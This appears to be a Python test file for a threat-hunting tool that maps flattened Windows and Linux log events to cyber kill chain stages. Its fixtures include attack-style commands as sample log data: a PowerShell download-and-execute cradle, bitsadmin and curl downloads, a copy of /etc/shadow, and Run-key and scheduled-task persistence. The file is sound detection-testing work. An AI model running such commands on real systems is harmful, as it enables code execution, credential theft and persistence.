"""map_events_to_kill_chain must map the event shapes this codebase actually produces.

Regression: `map_event_to_stage` only read nested ECS `event.code`/`event.action`
and never read `message`, so the documented chain
`map_events_to_kill_chain(events=hunt_result["events"])` returned 0 stages —
the hunt tools (smart_search / threat_hunt_search / get_host_activity_timeline)
emit *flattened* events (`code`/`name`/`message`, no nested `event` object).

These tests pin the three supported shapes (nested ECS `_source`, flat-dotted,
leaf-key + free-text) and guard the original nested-action path.
"""

from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))


def _C():
    from src.clients.common.cyber_kill_chain import CyberKillChainClient

    return CyberKillChainClient


def _names(stages) -> set[str]:
    return {s.name for s in stages}


# --- flattened hunt-tool events (the bug) ----------------------------------


def test_flattened_powershell_cradle_event_maps():
    """A threat_hunt_search / smart_search event: leaf `code`/`name` + `message`."""
    event = {
        "@timestamp": "2026-07-04T13:05:34Z",
        "code": "4104",
        "name": "EC2AMAZ-V7PO3ME",
        "message": "IEX (New-Object Net.WebClient).DownloadString('http://10.50.1.99/cs-range')",
    }
    stages = _names(_C().map_event_to_stage(event))
    assert stages, "flattened hunt event mapped to 0 stages (the regression)"
    # 4104 is registered under Exploitation, and the cradle content confirms it.
    assert "EXPLOITATION" in stages


def test_flattened_dns_beacon_event_maps_c2():
    """Sysmon DNS (EID 22) flattened event with the beacon domain in `message`."""
    event = {
        "code": "22",
        "name": "SYSTEM",
        "message": "Dns query:\nQueryName: telemetry-483920.example.com\nImage: powershell.exe",
    }
    stages = _names(_C().map_event_to_stage(event))
    assert "COMMAND_AND_CONTROL" in stages  # via event code 22 and 'telemetry-' content


def test_flattened_persistence_event_maps_installation():
    """Run-key persistence lives only in the command text on this feed."""
    event = {
        "code": "4104",
        "message": r"reg add HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run /v WindowsCache /d C:\Path\x.exe",
    }
    assert "INSTALLATION" in _names(_C().map_event_to_stage(event))


def test_flat_dotted_event_maps():
    """Some tools emit dotted keys: {"event.code": ..., "event.action": ...}."""
    event = {
        "event.code": "4688",
        "event.action": "created-process",
        "message": "bitsadmin /transfer /download https://example.com/update.txt",
    }
    stages = _names(_C().map_event_to_stage(event))
    # code 4688 -> Exploitation/Installation, action 'create' -> Installation,
    # bitsadmin content -> Delivery.
    assert "INSTALLATION" in stages
    assert "DELIVERY" in stages


# --- linux auditbeat flattened events --------------------------------------


def test_linux_curl_ingress_maps_delivery():
    event = {
        "process.name": "curl",
        "message": "curl -s -o /tmp/.cache.bin https://www.example.com",
    }
    assert "DELIVERY" in _names(_C().map_event_to_stage(event))


def test_linux_shadow_read_maps_actions_on_objectives():
    event = {"message": "cat /etc/shadow > /tmp/.sysinfo.cache"}
    assert "ACTIONS_ON_OBJECTIVES" in _names(_C().map_event_to_stage(event))


# --- raw ES _source documents (the pre-fix "worked before" path) -----------


def test_raw_source_document_still_maps():
    """Mirrors the tool: event_data = hit.get("_source", hit) before mapping."""
    hit = {
        "_index": ".ds-winlogbeat-8.15.3",
        "_id": "abc",
        "_source": {
            "event": {"code": "4688", "action": "created-process"},
            "message": "powershell.exe -EncodedCommand VwBy...",
        },
    }
    event_data = hit.get("_source", hit)  # the extraction map_events_to_kill_chain performs
    stages = _names(_C().map_event_to_stage(event_data))
    assert "INSTALLATION" in stages  # nested event.action 'create' still works


def test_regression_nested_action_only_still_maps():
    """Guard the original behaviour: nested event.action keyword, no message/code."""
    event = {"event": {"action": "credential-dumped"}}
    assert "ACTIONS_ON_OBJECTIVES" in _names(_C().map_event_to_stage(event))


# --- robustness ------------------------------------------------------------


def test_empty_and_non_dict_inputs_do_not_crash():
    assert _C().map_event_to_stage({}) == []
    assert _C().map_event_to_stage("not-a-dict") == []
    assert _C().map_event_to_stage(None) == []


def test_tool_level_chain_over_flattened_events():
    """End-to-end shape: a list of flattened events must yield >0 stages
    (previously 0), matching the documented map_events_to_kill_chain workflow."""
    C = _C()
    events = [
        {"code": "4104", "message": "IEX (New-Object Net.WebClient).DownloadString('http://10.50.1.99/x')"},
        {"code": "4688", "message": r"schtasks /create /tn spawn /tr C:\windows\system32\cmd.exe"},
        {"code": "22", "message": "QueryName: telemetry-9.example.com"},
        {"message": "Compress-Archive -Path C:\\Users -DestinationPath data.zip"},
    ]
    identified = {name for e in events for name in _names(C.map_event_to_stage(e))}
    # Exploitation (cradle), Installation (schtasks), C2 (dns beacon), Actions (archive).
    assert {"EXPLOITATION", "INSTALLATION", "COMMAND_AND_CONTROL", "ACTIONS_ON_OBJECTIVES"} <= identified
